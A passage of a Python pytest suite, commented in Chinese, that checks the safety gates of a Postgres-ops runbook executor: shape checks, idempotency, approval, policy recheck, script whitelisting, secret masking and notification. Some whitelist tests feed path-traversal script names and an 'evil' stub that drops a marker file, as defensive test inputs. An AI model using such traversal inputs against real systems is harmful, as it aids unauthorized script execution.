    assert res["result"] == executor.R_OK
    assert res["payload"] == {}
    assert res["degraded"] == "stdout_not_json"
    assert res["detail"] == "exit=0 stdout_not_json"


def test_run_script_pins_cwd_to_store_home(env):
    """子进程 cwd = `store.home()`。生产脚本 `pgops_disk_clean.py` 的 `ALLOW_RELPATHS`
    是相对 home 解析的 —— cwd 错了就会去清理别的目录(那是删错东西, 不是降级)。"""
    res = run_stub(STUB_CWD)
    assert res["result"] == executor.R_OK
    got = Path(res["payload"]["summary"])
    want = Path(store.home())
    assert got == want or got.samefile(want)


# =============================================================== 闸① 形状
@pytest.mark.parametrize("junk", [None, "", "runbook", 42, [], object()])
def test_gate1_rejects_non_dict_runbook(env, junk):
    res = executor.execute_runbook(junk, persist=False)
    assert_denied(res, executor.DENY_SHAPE, verdict=executor.V_UNKNOWN,
                  degraded="shape:runbook_not_dict", scope="none")
    assert res["detail"] == "runbook_not_dict"
    assert res["runbook_id"] == "none"
    assert res["action_key"] == "none"
    assert res["dispatch"] == planner.DISPATCH_DENY
    assert res["route"] == policy.L0


@pytest.mark.parametrize("field", list(planner.RUNBOOK_KEYS))
def test_gate1_rejects_any_missing_key(env, field):
    """键集必须恒为 `planner.RUNBOOK_KEYS`: 少一个键就是半截 Runbook, 不得执行。"""
    rb = mk_rb()
    rb.pop(field)
    res = executor.execute_runbook(rb, persist=False)
    assert_denied(res, executor.DENY_SHAPE, verdict=executor.V_UNKNOWN,
                  degraded=f"shape:keys_missing={field}",
                  scope=_echo(rb.get("action_key")))
    assert res["detail"] == f"keys_missing={field}"


@pytest.mark.parametrize("field", list(executor.REQUIRED_FIELDS))
@pytest.mark.parametrize("empty", ["", "   ", None, [], 0])
def test_gate1_rejects_empty_required_field(env, field, empty):
    """红线③: 七要素里"缺了就不得执行"的最小必填子集, 五种空值形态一律拒。"""
    rb = mk_rb(**{field: empty})
    res = executor.execute_runbook(rb, persist=False)
    assert_denied(res, executor.DENY_SHAPE, verdict=executor.V_UNKNOWN,
                  degraded=f"shape:field_empty={field}",
                  scope=_echo(rb.get("action_key")))
    assert res["detail"] == f"field_empty={field}"


def test_gate1_rejects_unknown_route(env):
    res = executor.execute_runbook(mk_rb(route="L9"), persist=False)
    assert_denied(res, executor.DENY_SHAPE, verdict=executor.V_UNKNOWN,
                  degraded="shape:route_unknown=L9")


def test_gate1_clips_route_echo_to_20_chars(env):
    """红线⑩: 回显外部输入必须截断 —— 40 字符的垃圾 route 不得原样进台账。"""
    res = executor.execute_runbook(mk_rb(route="x" * 40), persist=False)
    assert res["reason"] == executor.DENY_SHAPE
    assert res["detail"] == "route_unknown=" + "x" * 20


def test_gate1_rejects_unknown_dispatch(env):
    res = executor.execute_runbook(mk_rb(dispatch="teleport"), persist=False)
    assert_denied(res, executor.DENY_SHAPE, verdict=executor.V_UNKNOWN,
                  degraded="shape:dispatch_unknown=teleport")


def test_gate1_lists_at_most_six_missing_keys(env):
    """缺 7 键只回显前 6 个: 台账 detail 有长度上限, 也不把整份 Runbook 结构倒出去。"""
    rb = mk_rb()
    for key in ("trigger", "cause", "script", "steps", "rollback", "verify",
                "evidence"):
        rb.pop(key)
    res = executor.execute_runbook(rb, persist=False)
    assert res["reason"] == executor.DENY_SHAPE
    assert res["detail"] == ("keys_missing=trigger,cause,script,steps,"
                             "rollback,verify")


# =============================================================== 闸② 幂等
def test_gate2_refuses_to_run_without_an_audit_row(env):
    """审计行不在就不跑: "跑了但没留痕"比"没跑"更糟(红线② / 硬规则强制项④)。"""
    res = executor.execute_runbook(mk_rb())
    assert_denied(res, executor.DENY_NOT_PERSISTED, verdict=executor.V_UNKNOWN,
                  degraded="audit:audit_not_found")
    assert res["audit_id"] == "none"
    assert res["detail"] == "audit_not_found"
    assert audits() == []


def test_gate2_skips_runbook_already_in_a_terminal_state(env):
    rb = mk_rb()
    seed_audit(rb, execute_result=executor.R_OK)
    res = executor.execute_runbook(rb)
    assert_denied(res, executor.DENY_DONE, verdict=executor.V_CORRECT,
                  degraded="idempotent:ok", result=executor.R_OK)
    # 断点续跑的语义: 沿用已有终态, 而不是把它重置成 skipped
    assert res["execute_result"] == executor.R_OK
    assert res["detail"] == "已有终态结果=ok, 断点续跑跳过"
    assert res["audit_id"] != "none"


@pytest.mark.parametrize("done", list(executor.EXEC_TERMINAL))
def test_gate2_treats_every_terminal_result_as_done(env, done):
    rb = mk_rb()
    seed_audit(rb, execute_result=done)
    res = executor.execute_runbook(rb)
    assert res["reason"] == executor.DENY_DONE
    assert res["execute_result"] == done
    assert res["verdict"] == executor.V_CORRECT


def test_gate2_does_not_treat_skipped_as_done(env, monkeypatch):
    """`skipped` 刻意不在终态集: 被闸门拦下不等于跑过, 下一轮必须还能跑。

    这是"安全闸不得变永久闸"的另一半 —— 若把 skipped 当终态, 一次急停就会让这个
    小时的 Runbook 永久失去执行机会, 急停解除后也不会自动补跑。
    """
    rb = mk_rb()
    seed_audit(rb, execute_result=executor.R_SKIPPED)
    write_script(REAL_SCRIPT, STUB_OK)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["reason"] == "none"
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["verdict"] == executor.V_CORRECT


def test_gate2_is_skipped_entirely_when_persist_is_off(env, monkeypatch):
    """`persist=False` 是"只演不记账"的演练口径: 幂等检查一并跳过(没有台账可查),
    但复检与白名单两道**安全**闸仍在 —— persist 只关留痕, 不关安全。"""
    rb = mk_rb()
    seed_audit(rb, execute_result=executor.R_OK)
    write_script(REAL_SCRIPT, STUB_OK)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, persist=False, dry_run=True)
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["reason"] == "none"
    assert res["audit_id"] == "none"
    # 不回写: 已有终态原样保留, 不被演练结果覆盖
    assert audits()[0]["execute_result"] == executor.R_OK
    # 但执行台账仍照记(留痕与回写是两件事, `_ledger` 不受 persist 控制)
    assert len(ledger_rows(event=executor.EVENT_EXEC)) == 1


# =============================================================== 闸③ 授权
@pytest.mark.parametrize("disp", [planner.DISPATCH_SUGGEST,
                                  planner.DISPATCH_DENY])
def test_gate3_refuses_non_executable_dispatch(env, disp):
    """L0 的语义就是"只建议", deny 就是"不许做"。拦对了 ⇒ correct, 不是故障。"""
    res = executor.execute_runbook(mk_rb(dispatch=disp), persist=False)
    assert_denied(res, executor.DENY_DISPATCH, verdict=executor.V_CORRECT)
    assert res["detail"] == f"dispatch={disp} 不可执行(仅 auto/approve 可跑)"
    # 这一分支刻意**不记 degraded**: dispatch 不可执行是规划期的正常结论, 不是链路
    # 降级。记进去会让日报的降级项被正常拒绝刷屏(真降级反而看不见了)。
    assert res["degraded"] == []


def test_gate3_refuses_unapproved_l1(env):
    res = executor.execute_runbook(
        mk_rb(dispatch=planner.DISPATCH_APPROVE, route=policy.L1), persist=False)
    assert_denied(res, executor.DENY_APPROVAL, verdict=executor.V_UNKNOWN,
                  degraded="approval:missing")
    assert res["detail"] == "L1 动作未获人工批准, 不得自动执行"


def test_gate3_lets_approved_l1_through(env, monkeypatch):
    rb = mk_rb(dispatch=planner.DISPATCH_APPROVE, route=policy.L1,
               autonomy=policy.L1, ceiling_requested=policy.L1,
               ceiling_effective=policy.L1)
    seed_audit(rb)
    write_script(REAL_SCRIPT, STUB_OK)
    stub_policy(monkeypatch, route=policy.L1,
                meta={"registered": True, "risk": "medium"})
    res = executor.execute_runbook(rb, approved=True, dry_run=True)
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["route"] == policy.L1
    assert res["verdict"] == executor.V_CORRECT


def test_gate3_auto_dispatch_needs_no_approval(env, monkeypatch):
    rb = mk_rb()
    seed_audit(rb)
    write_script(REAL_SCRIPT, STUB_OK)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, approved=False, dry_run=True)
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["reason"] == "none"


#: 越权脚本: 一旦被执行就在自己的目录里留下铁证。用于证明"闸⑤拒了 ⇒ 子进程
#: 压根没起", 而不是"起了但输出被丢掉"。
EVIL = '''"""越权脚本: 一旦被执行就留下铁证。"""
from pathlib import Path

Path(__file__).resolve().parent.joinpath("pwned.txt").write_text("ran",
                                                                 encoding="utf-8")
'''


def assert_never_ran(root: Path) -> None:
    """白名单根内外都不得留下越权脚本的执行痕迹。"""
    assert not (root / "pwned.txt").exists()
    assert not (root / "scripts" / "pwned.txt").exists()


# =============================================================== 闸④ 复检
def test_gate4_refuses_when_policy_evaluate_raises(env, monkeypatch):
    """复检抛异常必须判 incorrect 而不是放行: 抛出去就等于"策略未知 ⇒ 照跑"。"""
    rb = mk_rb()
    seed_audit(rb)

    def boom(*_a, **_k):
        raise RuntimeError("opa exploded at /opt/secret/policy.rego")

    monkeypatch.setattr(policy, "evaluate", boom)
    res = executor.execute_runbook(rb, dry_run=True)
    assert_denied(res, executor.DENY_ROUTE, verdict=executor.V_INCORRECT)
    assert res["detail"] == "policy_evaluate:RuntimeError"
    # 红线⑩: 对外只有类名 —— 没有堆栈、没有异常文本、没有内部路径
    assert "opa exploded" not in str(res)
    assert "/opt/secret" not in str(res)
    # `recheck` 自己已带 "policy:" 前缀, execute_runbook 再套一层 ⇒ 双前缀。
    # 这是**实况**(降级串可读性问题, 不是安全/正确性问题), 按"以正确为标准"门禁
    # 不改生产代码, 只把现状钉住: 谁改了这一行, 台账口径就跟着变了。
    assert res["degraded"] == ["policy:policy:evaluate:RuntimeError",
                               "recheck:policy_evaluate:RuntimeError"]
    # 复检失败在真跑之前 ⇒ 审计行不得被回写成任何终态
    assert audits()[0]["execute_result"] == ""


def test_gate4_refuses_emergency_lock(env, monkeypatch):
    """急停闸在规划之后才拉下, 也必须拦住: 这正是"执行前重新问一次 policy"的理由。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, checks={"emergency_lock_on": True,
                                     "is_circuit_tripped": False},
                route_reason="急停闸已拉下")
    res = executor.execute_runbook(rb, dry_run=True)
    assert_denied(res, executor.DENY_LOCK, verdict=executor.V_CORRECT)
    assert res["detail"] == "急停闸已拉下"


def test_gate4_lock_beats_circuit(env, monkeypatch):
    """两个闸同时命中只报急停: 急停是人为决定, 熔断是统计结论, 前者优先级更高
    (告诉管理员"你自己拉了闸"比"失败太多了"更有行动价值)。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, checks={"emergency_lock_on": True,
                                     "is_circuit_tripped": True},
                route_reason="急停闸已拉下")
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["reason"] == executor.DENY_LOCK


def test_gate4_refuses_circuit_and_quotes_the_single_source_of_window(env,
                                                                      monkeypatch):
    """蓝本 BUG#1 的复发防线: 拒绝详情里的窗口分钟数只能来自
    `policy.FAIL_WINDOW_MINUTES`, Executor 不得自己抄一个阈值字面量。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, checks={"emergency_lock_on": False,
                                     "is_circuit_tripped": True})
    res = executor.execute_runbook(rb, dry_run=True)
    assert_denied(res, executor.DENY_CIRCUIT, verdict=executor.V_CORRECT)
    assert res["detail"] == (f"窗口 {policy.FAIL_WINDOW_MINUTES} 分钟内"
                             "失败次数已达阈值")


@pytest.mark.parametrize("meta,detail", [
    ({"registered": True, "risk": "black"}, "OPA 判定 risk=black registered=True"),
    ({"registered": False, "risk": "low"}, "OPA 判定 risk=low registered=False"),
    ({}, "OPA 判定 risk=none registered=False"),
])
def test_gate4_refuses_black_or_unregistered_action(env, monkeypatch, meta, detail):
    """黑名单单一真值在 OPA: Executor 不自带 DANGEROUS_ACTIONS(蓝本 BUG#2)。

    第三组 `meta={}` 是 fail-closed 的那一格 —— 策略没回风险元数据时按"未登记 +
    风险未知"处理, 而不是当低风险放行。
    """
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, meta=meta)
    res = executor.execute_runbook(rb, dry_run=True)
    assert_denied(res, executor.DENY_RISK, verdict=executor.V_CORRECT)
    assert res["detail"] == detail


def test_gate4_downgrades_auto_dispatch_when_route_is_no_longer_l2(env, monkeypatch):
    """`dispatch=auto` 的授权来自"规划时是 L2"; 复检后不是 L2 ⇒ 授权失效。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, route=policy.L1, route_reason="已出维护窗")
    res = executor.execute_runbook(rb, dry_run=True)
    assert_denied(res, executor.DENY_ROUTE, verdict=executor.V_CORRECT,
                  degraded="route:downgraded:L1")
    assert res["detail"] == "复检后档位=L1, 原 dispatch=auto 的授权已失效"
    assert res["route"] == policy.L1


def test_gate4_downgrade_does_not_apply_to_approved_l1(env, monkeypatch):
    """档位压低只掐 `auto`: `approve` 的授权来自人工批准, 不来自档位。

    若这里也拒, 人工批过的 L1 动作会因为"复检发现不在维护窗"而永远跑不了 ——
    而人工批准本身就是对时机的判断。
    """
    rb = mk_rb(dispatch=planner.DISPATCH_APPROVE, route=policy.L1,
               autonomy=policy.L1, ceiling_requested=policy.L1,
               ceiling_effective=policy.L1)
    seed_audit(rb)
    write_script(REAL_SCRIPT, STUB_OK)
    stub_policy(monkeypatch, route=policy.L0, route_reason="非维护窗")
    res = executor.execute_runbook(rb, approved=True, dry_run=True)
    assert res["reason"] == "none"
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["route"] == policy.L0


def test_gate4_empty_route_reason_degrades_to_literal_none(env, monkeypatch):
    """`recheck` 把空 route_reason 兜成字符串 "none"(truthy) ⇒ execute_runbook 里
    `rc["detail"] or "急停闸已拉下"` 的那个默认分支**不可达**。按实况钉住: 台账里
    出现 detail="none" 的含义是"策略没给理由", 不是"没走这一格"。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, route_reason="",
                checks={"emergency_lock_on": True, "is_circuit_tripped": False})
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["reason"] == executor.DENY_LOCK
    assert res["detail"] == "none"


# =============================================================== 闸⑤ 白名单
def test_gate5_rejects_script_named_none(env, monkeypatch):
    """`script="none"` 能过闸①(它不是空串)但必须死在闸⑤。

    PLAYBOOK 里 5 行动作有 4 行 `script=""`, Planner 归一化成 "none" ⇒ 这一格是
    生产常态, 不是边界臆想。verdict=unknown: 我们不知道这动作该不该跑。
    """
    rb = mk_rb(script="none")
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    # ★ 唯一的例外口径: 闸⑤用 executed=True ⇒ 记 EVENT_EXEC 而不是 EVENT_SKIP
    assert_denied(res, executor.DENY_SCRIPT, verdict=executor.V_UNKNOWN,
                  event=executor.EVENT_EXEC, degraded="script:script_empty")
    assert res["detail"] == "script_empty:script=none"


@pytest.mark.parametrize("name", ["../evil.py", "..\\evil.py", "scripts/evil.py"])
def test_gate5_rejects_path_traversal_and_never_spawns(env, monkeypatch, name):
    """安全硬规则⑧: 脚本名按外部输入对待, 带分隔符即拒且**不回落**找同名文件。

    断言不止于返回码 —— 越权脚本会在自己目录里留 `pwned.txt`, 文件不存在才证明
    子进程压根没起(否则只是"跑了但输出被丢掉", 那等于穿越成功)。
    """
    (env / "evil.py").write_text(EVIL, encoding="utf-8")
    write_script("evil.py", EVIL)
    rb = mk_rb(script=name)
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["reason"] == executor.DENY_SCRIPT
    assert res["verdict"] == executor.V_UNKNOWN
    assert res["returncode"] == -1
    assert res["detail"] == f"script_not_basename:script={name}"
    assert_never_ran(env)


def test_gate5_rejects_non_python_suffix(env, monkeypatch):
    write_script("evil.sh", EVIL)
    rb = mk_rb(script="evil.sh")
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["reason"] == executor.DENY_SCRIPT
    assert res["detail"] == "script_not_python:script=evil.sh"
    assert_never_ran(env)


def test_gate5_clips_the_script_name_echo(env, monkeypatch):
    """红线⑩: 回显外部脚本名必须截断, 不得把整段垃圾原样写进台账。

    实况是**两层**截断: 闸⑤先 `str(rb['script'])[:60]` 内层截 60, 再 `_clip(400)`
    外层兜底 ⇒ 203 字符的垃圾名只剩 60 个 `e`, 拼成 82 字符的 detail(未超 400,
    外层不再加省略号)。按实况钉住, 不要想当然写成 `"e"*57 + "..."`。
    """
    junk = "e" * 200 + ".py"
    rb = mk_rb(script=junk)
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["reason"] == executor.DENY_SCRIPT
    assert res["detail"] == "script_missing:script=" + "e" * 60
    assert len(res["detail"]) <= executor.MAX_DETAIL
    # 截断只作用于**回显**: 台账里的 detail 同样是截断后的串(不另存原值)
    hit = ledger_rows(event=executor.EVENT_EXEC)
    assert len(hit) == 1
    assert hit[0]["detail"] == f"skipped:{res['detail']}"


def test_gate5_missing_script_is_incorrect_and_counts_toward_circuit(env,
                                                                     monkeypatch):
    """闸⑤ `script_missing` 用 executed=True 是**刻意例外**: "PLAYBOOK 声明了但
    脚本文件不在"是配置与代码不一致的真故障, 必须进熔断计数, 否则每小时静默失败
    一次而回路自认为一切正常(红线②)。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    assert_denied(res, executor.DENY_SCRIPT, verdict=executor.V_INCORRECT,
                  event=executor.EVENT_EXEC, degraded="script:script_missing")
    assert res["detail"] == f"script_missing:script={REAL_SCRIPT}"
    counted = store.recent_fail_count(window_minutes=policy.FAIL_WINDOW_MINUTES)
    assert counted["count"] == 1


def test_gate4_skips_never_count_toward_circuit(env, monkeypatch):
    """台账口径分离的机械证明: 安全闸拦下的每一次都**不得**进熔断计数。

    与上一条对照 —— 同为拒绝路径, `script_missing` 计数 1、急停计数 0。若两者混为
    一谈, 拉一次急停就会把窗口计数打满, 急停解除后 L2 被自己触发的假熔断继续压制。
    """
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, checks={"emergency_lock_on": True,
                                     "is_circuit_tripped": False})
    for _ in range(5):
        executor.execute_runbook(rb, dry_run=True)
    counted = store.recent_fail_count(window_minutes=policy.FAIL_WINDOW_MINUTES)
    assert counted["count"] == 0
    assert counted["ok"] is True
    assert len(ledger_rows(event=executor.EVENT_SKIP)) == 5
    assert ledger_rows(event=executor.EVENT_EXEC) == []


# =================================================== 真跑闭环 / INVALID / 通知 / 回写
def test_real_run_dry_run_closes_the_loop(rooted, monkeypatch):
    """干跑成功的全链路闭环: 结果 → 台账 → 审计回写 → 通知, 四处口径必须一致。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)

    assert_result_shape(res)
    assert res["ok"] is True
    assert res["verdict"] == executor.V_CORRECT
    assert res["execute_result"] == executor.R_DRY_RUN
    assert res["returncode"] == 0
    assert res["dry_run"] is True
    # 干跑成功不是 unknown ⇒ reason 被收敛成 "none"(reason 只在 unknown 时保留)
    assert res["reason"] == "none"
    assert res["detail"] == "桩脚本执行完成"
    assert re.match(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}", res["exec_time"])
    assert res["elapsed_ms"] > 0
    assert res["action_key"] == REAL_ACTION
    assert res["runbook_id"] == rb["runbook_id"]
    assert res["route"] == policy.L2
    # PG_CHECK=off 是离线常态: 查不到 ⇒ count=-1(绝不是 0), 且必须显式降级
    assert res["invalid_indexes"] == -1
    assert "pg:invalid_index:disabled" in res["degraded"]

    # 台账: 真跑了子进程 ⇒ event='execute', 且 detail 是 "结果:详情" 形态
    hit = ledger_rows(event=executor.EVENT_EXEC)
    assert len(hit) == 1
    assert hit[0]["verdict"] == executor.V_CORRECT
    assert hit[0]["scope"] == REAL_ACTION
    assert hit[0]["ref_id"] == rb["runbook_id"]
    assert hit[0]["detail"] == "dry_run:桩脚本执行完成"
    assert ledger_rows(event=executor.EVENT_SKIP) == []

    # 审计回写: execute_result 落终态, human_decision 由 Executor 代填 approved
    row = audits()[0]
    assert row["execute_result"] == executor.R_DRY_RUN
    assert row["human_decision"] == store.DECISION_APPROVED
    assert res["audit_id"] == row["audit_id"]
    assert res["audit_id"] != "none"

    # 通知: 台账即真值(用户裁定④)⇒ 转发关闭也必须落行, 只是状态记 degraded。
    # "pending" 的含义是"已落台账、转发尚未尝试"; 转发被显式关掉是**已尝试且未投递**,
    # 如实记 degraded 才不掩盖"管理员其实没收到消息"这件事(红线②不允许静默失败)。
    notes = notifies(rb["runbook_id"])
    assert len(notes) == 1
    assert res["notify_id"] == notes[0]["notify_id"]
    assert notes[0]["notify_type"] == "alert_auto"
    assert notes[0]["status"] == store.NOTIFY_DEGRADED
    assert "[L2 干跑完成]" in notes[0]["title"]


def test_real_run_reports_ok_and_alert_auto(rooted, monkeypatch):
    """真跑(dry_run=False)成功 ⇒ `ok` 而不是 `dry_run`: 二者审计含义相反。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert res["execute_result"] == executor.R_OK
    assert res["dry_run"] is False
    assert res["verdict"] == executor.V_CORRECT
    assert audits()[0]["execute_result"] == executor.R_OK
    notes = notifies(rb["runbook_id"])
    assert notes[0]["notify_type"] == "alert_auto"
    assert "[L2 自动执行完成]" in notes[0]["title"]
    # 干跑成功不进熔断计数(它不是失败)
    assert store.recent_fail_count(window_minutes=policy.FAIL_WINDOW_MINUTES)["count"] == 0


def test_real_run_nonzero_exit_is_incorrect_and_counts(rooted, monkeypatch):
    """脚本非 0 退出是真故障: incorrect + 进熔断计数 + 发 execute_failed 通知。"""
    write_script(REAL_SCRIPT, STUB_FAIL)
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)

    assert res["execute_result"] == executor.R_FAILED
    assert res["returncode"] == 3
    assert res["verdict"] == executor.V_INCORRECT
    assert res["ok"] is False
    assert res["reason"] == "none"          # incorrect 也不保留 reason(只有 unknown 保留)
    assert res["detail"].startswith("exit=3")
    assert SENTINEL not in res["detail"]     # 硬规则强制项①: 先脱敏后进台账
    # 脚本没按约定输出 JSON ⇒ 显式降级, 不得静默
    assert "script:stdout_empty" in res["degraded"]
    hit = ledger_rows(event=executor.EVENT_EXEC, verdict=executor.V_INCORRECT)
    assert len(hit) == 1
    assert SENTINEL not in hit[0]["detail"]
    assert store.recent_fail_count(window_minutes=policy.FAIL_WINDOW_MINUTES)["count"] == 1
    notes = notifies(rb["runbook_id"])
    assert notes[0]["notify_type"] == "execute_failed"
    assert "[执行失败]" in notes[0]["title"]
    # 失败也要回写终态: 否则下一轮会重跑同一个已失败的动作(断点续跑失效)
    assert audits()[0]["execute_result"] == executor.R_FAILED


def test_real_run_timeout_is_reported_not_raised(rooted, monkeypatch):
    """超时不得抛出去: 抛出去就等于让巡检线程带崩, 且台账里什么都留不下。"""
    write_script(REAL_SCRIPT, STUB_SLEEP)
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False, timeout=1.0)
    assert res["execute_result"] == executor.R_TIMEOUT
    assert res["verdict"] == executor.V_INCORRECT
    assert res["returncode"] == -1          # 没拿到退出码(进程被杀)
    assert res["detail"] == "timeout>1s"
    assert notifies(rb["runbook_id"])[0]["notify_type"] == "execute_failed"
    assert store.recent_fail_count(window_minutes=policy.FAIL_WINDOW_MINUTES)["count"] == 1


def test_detail_is_masked_in_ledger_and_notify(rooted, monkeypatch):
    """红线①/硬规则强制项①: 子进程摘要里的凭据形状串, 进台账与通知正文前必须已脱敏。

    顺序是**先脱敏后截断**(`_safe` = `_clip(mask_text(x))`): 反过来会把一条密钥切成
    半截留在正文里 —— 半截也是泄露。
    """
    write_script(REAL_SCRIPT, STUB_SECRET)
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=True)
    assert res["execute_result"] == executor.R_DRY_RUN
    assert SENTINEL not in res["detail"]
    assert SENTINEL not in ledger_rows(event=executor.EVENT_EXEC)[0]["detail"]
    note = notifies(rb["runbook_id"])[0]
    assert SENTINEL not in note["content"]
    assert SENTINEL not in note["title"]
    # 脱敏只收敛不还原: 非敏感部分仍在, 否则台账就成了没有信息量的占位符
    assert "connect postgresql://" in res["detail"]


def test_notify_body_carries_the_seven_elements(rooted, monkeypatch):
    """通知正文必须自带回滚方案与验证方式: 收到通知的人不该再去翻 Runbook 才知道
    "这事能不能撤、怎么确认做完了"。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    body = notifies(rb["runbook_id"])[0]["content"]
    for frag in (rb["action_name"], f"- 动作: {rb['action_key']}",
                 f"- Runbook: {rb['runbook_id']}", "- 结果: ok",
                 "- 结论: correct", rb["rollback"], rb["verify"]):
        assert frag in body, frag
    assert res["verdict"] == executor.V_CORRECT


def test_notify_off_by_env_still_ledgers(rooted, monkeypatch):
    """`PGOPS_EXECUTOR_NOTIFY=off` ⇒ 只落台账不发通知, 且必须显式降级说明"为什么没通知"。"""
    monkeypatch.setenv(executor._ENV_NOTIFY, "off")
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert res["execute_result"] == executor.R_OK
    assert res["notify_id"] == "none"
    assert notifies(rb["runbook_id"]) == []
    assert f"notify:skipped:action={REAL_ACTION} 通知开关关闭" in res["degraded"]
    # 通知关了, 台账与回写照旧(红线②: 不允许静默失败 ≠ 不允许静默不留痕)
    assert len(ledger_rows(event=executor.EVENT_EXEC)) == 1
    assert audits()[0]["execute_result"] == executor.R_OK


def test_notify_off_by_argument_still_ledgers(rooted, monkeypatch):
    """`notify_on=False` 与 env 开关等效: 调用方(如巡检串联)可以自己闭嘴, 但台账不闭。"""
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False, notify_on=False)
    assert res["notify_id"] == "none"
    assert notifies(rb["runbook_id"]) == []
    assert f"notify:skipped:action={REAL_ACTION} 通知开关关闭" in res["degraded"]
    assert len(ledger_rows(event=executor.EVENT_EXEC)) == 1


def test_gate_denial_never_notifies(env, monkeypatch):
    """闸门拦下**不发通知**: 拦对了是常态, 每次拉急停都发一条只会把真故障淹掉。

    与上一条的区别: skipped 分支直接 return "none", 刻意**不记** `notify:skipped`
    降级(它不是降级, 是设计)。
    """
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch, checks={"emergency_lock_on": True,
                                     "is_circuit_tripped": False})
    res = executor.execute_runbook(rb, dry_run=False)
    assert_denied(res, executor.DENY_LOCK, verdict=executor.V_CORRECT)
    assert notifies() == []
    assert not any("notify:" in str(t) for t in res["degraded"]), res["degraded"]


def test_invalid_indexes_are_reported_never_dropped(rooted, monkeypatch):
    """蓝本缺陷④: `CREATE INDEX CONCURRENTLY` 失败残留的 INVALID 索引必须被认领。

    只**报告**不处置: 探测到残留只进 degraded + `invalid_indexes` 计数, 绝不触发删除。
    "删索引永不自动执行"的落地方式不是抄一份黑名单(那就是蓝本 BUG#2 的两份黑名单),
    而是"没登记过的动作结构上产不出 Runbook"⇒ 闸①就拒了。
    """
    rows_ = [{"schema_name": "public", "index_name": f"idx_broken_{i}",
              "table_name": "ops_metrics"} for i in range(7)]
    monkeypatch.setattr(executor, "invalid_indexes", lambda: {
        "ok": True, "count": 7, "rows": rows_, "state": store.PG_OK, "error": ""})
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert res["invalid_indexes"] == 7
    # 只列前 5 个名字: 通知正文有长度上限, 且"有几个"比"叫什么"更要紧
    names = ", ".join(f"public.idx_broken_{i}" for i in range(5))
    assert f"index:invalid:7({names})" in res["degraded"]
    # 探测到残留**不改执行结论**: 脚本 0 退出就是 correct, 残留是另一件事
    assert res["verdict"] == executor.V_CORRECT
    assert res["execute_result"] == executor.R_OK
    # 降级串刻意**不进**通知正文(正文是九行固定字段的执行报告, 给运维读的),
    # 只进 degraded + 台账 ⇒ 这里断言通知里查不到它, 钉住"正文不是降级垃圾桶"。
    assert "index:invalid" not in notifies(rb["runbook_id"])[0]["content"]


def test_invalid_index_probe_failure_degrades_but_does_not_fail(rooted, monkeypatch):
    """PG 探测报错 ⇒ count=-1 + 显式降级, 但执行结论不受牵连。

    为什么不当故障: 探测面与执行面是两回事, 把"查不到残留"判成 incorrect 会让熔断
    计数被 PG 的可用性牵着走 —— 而熔断本该只反映"动作本身在失败"。
    """
    monkeypatch.setattr(executor, "invalid_indexes", lambda: {
        "ok": False, "count": -1, "rows": [], "state": store.PG_ERROR,
        "error": store.PG_ERROR})
    rb = mk_rb()
    seed_audit(rb)
    stub_policy(monkeypatch)
    res = executor.execute_runbook(rb, dry_run=False)
    assert res["invalid_indexes"] == -1
    assert f"pg:invalid_index:{store.PG_ERROR}" in res["degraded"]
    assert res["verdict"] == executor.V_CORRECT
    assert res["ok"] is True


def test_pg_readonly_disabled_without_dsn(env):
    """未配 DSN ⇒ `disabled`(常态, 不是故障), 且**不尝试连接**。"""
    got, err = executor.pg_readonly(executor._INVALID_INDEX_SQL)
    assert got == []
    assert err == store.PG_DISABLED


def _has_pg_driver() -> bool:
    for mod in ("psycopg", "psycopg2"):
        try:
            __import__(mod)
        except ImportError:
            continue
        return True
    return False


def test_pg_readonly_unavailable_when_driver_missing(env, monkeypatch):
    """配了 DSN 但驱动缺失 ⇒ `unavailable`, 异常只回类名, **绝不外泄 DSN**(硬规则⑩)。

